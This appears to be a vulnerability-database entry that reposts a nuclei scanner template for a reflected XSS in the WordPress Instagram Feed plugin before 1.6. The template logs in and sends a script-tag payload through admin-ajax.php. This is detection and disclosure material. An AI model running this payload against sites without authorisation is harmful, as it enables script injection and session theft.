---
title: 'wp-instagram-feed-xss: Instagram Feed < 1.6 - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: ''
product: wpinstagramfeedxss
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-instagram-feed-xss.yaml
biupoc_url: https://poc.biu.life/ti/-uzFTZAcbwvUogmRpPwoyB7U56uAj8gZ6e6bhIyY9Hk15Dx0TepOQ6wgwNFeJa3uJpHGzJT1dhtJj4YWiTCuDbjURoOOMEKEcTlaRd738sLfvg
references:
- https://wpscan.com/vulnerability/36d33de7-655e-40d9-9745-ed2e10836360/
- https://pentest-tools.com/vulnerabilities-exploits/instagram-feed-16-cross-site-scripting_28452
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-instagram-feed-xss.yaml
- https://s4e.io/tools/instagram-feed-16-xss-scanner
- https://patchstack.com/database/wordpress/plugin/instagram-feed/vulnerability/wordpress-instagram-feed-plugin-1-5-1-cross-site-scripting-xss-vulnerability
- https://www.exploit-db.com/exploits/40795
- https://dumpco.re/blog/xss-instagram-feed
- https://wpscan.com/plugin/instagram-feed/
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-instagram-feed-cross-site-scripting-1-5-1/
- https://seclists.org/fulldisclosure/2016/Nov/115
---

# wp-instagram-feed-xss: Instagram Feed < 1.6 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/-uzFTZAcbwvUogmRpPwoyB7U56uAj8gZ6e6bhIyY9Hk15Dx0TepOQ6wgwNFeJa3uJpHGzJT1dhtJj4YWiTCuDbjURoOOMEKEcTlaRd738sLfvg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：wpinstagramfeedxss
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

The Instagram Feed WordPress plugin before 1.6 contains a reflected cross-site scripting (XSS) vulnerability due to improper sanitization of user-supplied input, allowing attackers to inject malicious scripts via crafted requests.

## PoC

```yaml
id: wp-instagram-feed-xss

info:
  name: Instagram Feed < 1.6 - Cross-Site Scripting
  author: theamanrawat
  severity: medium
  description: |
    The Instagram Feed WordPress plugin before 1.6 contains a reflected cross-site scripting (XSS) vulnerability due to improper sanitization of user-supplied input, allowing attackers to inject malicious scripts via crafted requests.
  impact: |
    Attackers with administrator privileges can execute malicious Javascript in the context of the site, potentially stealing cookies or hijacking user sessions.
  remediation: |
    Update to version 1.6 or later.
  reference:
    - https://dumpco.re/blog/xss-instagram-feed
    - https://wordpress.org/plugins/instagram-feed
  metadata:
    verified: false
    max-requests: 2
    public-www: "/wp-content/plugins/instagram-feed/"
  tags: wordpress,wp,instagram-feed,xss,authenticated,vuln

flow: http(1) && http(2)

http:
  - raw:
      - |
        POST /wp-login.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        log={{username}}&pwd={{password}}&wp-submit=Log+In

    matchers:
      - type: dsl
        dsl:
          - status_code == 302
          - contains(header, "wordpress_logged_in")
        condition: and
        internal: true

  - raw:
      - |
        POST /wp-admin/admin-ajax.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded; charset=UTF-8

        action=sbi_auto_save_tokens&access_token=<script>alert(document.domain)</script>

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(content_type, "text/html")'
          - 'contains_all(body, "<script>alert(document.domain)</script>")'
        condition: and
# digest: 4a0a00473045022053a8407f0907c53e4b6476e7251bb54ddf2c9e022b5bc6be00140776c21a2d54022100c45c4aafaabbb2fb2ecb868f1a11eed1e956218935ff57f5e9dd73b3f7232d63:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-instagram-feed-xss-instagram-feed-1-6-cross-site-scripting.yaml`](../../pocs/2026/2026_wp-instagram-feed-xss-instagram-feed-1-6-cross-site-scripting.yaml)


## 参考链接

- https://wpscan.com/vulnerability/36d33de7-655e-40d9-9745-ed2e10836360/
- https://pentest-tools.com/vulnerabilities-exploits/instagram-feed-16-cross-site-scripting_28452
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-instagram-feed-xss.yaml
- https://s4e.io/tools/instagram-feed-16-xss-scanner
- https://patchstack.com/database/wordpress/plugin/instagram-feed/vulnerability/wordpress-instagram-feed-plugin-1-5-1-cross-site-scripting-xss-vulnerability
- https://www.exploit-db.com/exploits/40795
- https://dumpco.re/blog/xss-instagram-feed
- https://wpscan.com/plugin/instagram-feed/
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-instagram-feed-cross-site-scripting-1-5-1/
- https://seclists.org/fulldisclosure/2016/Nov/115
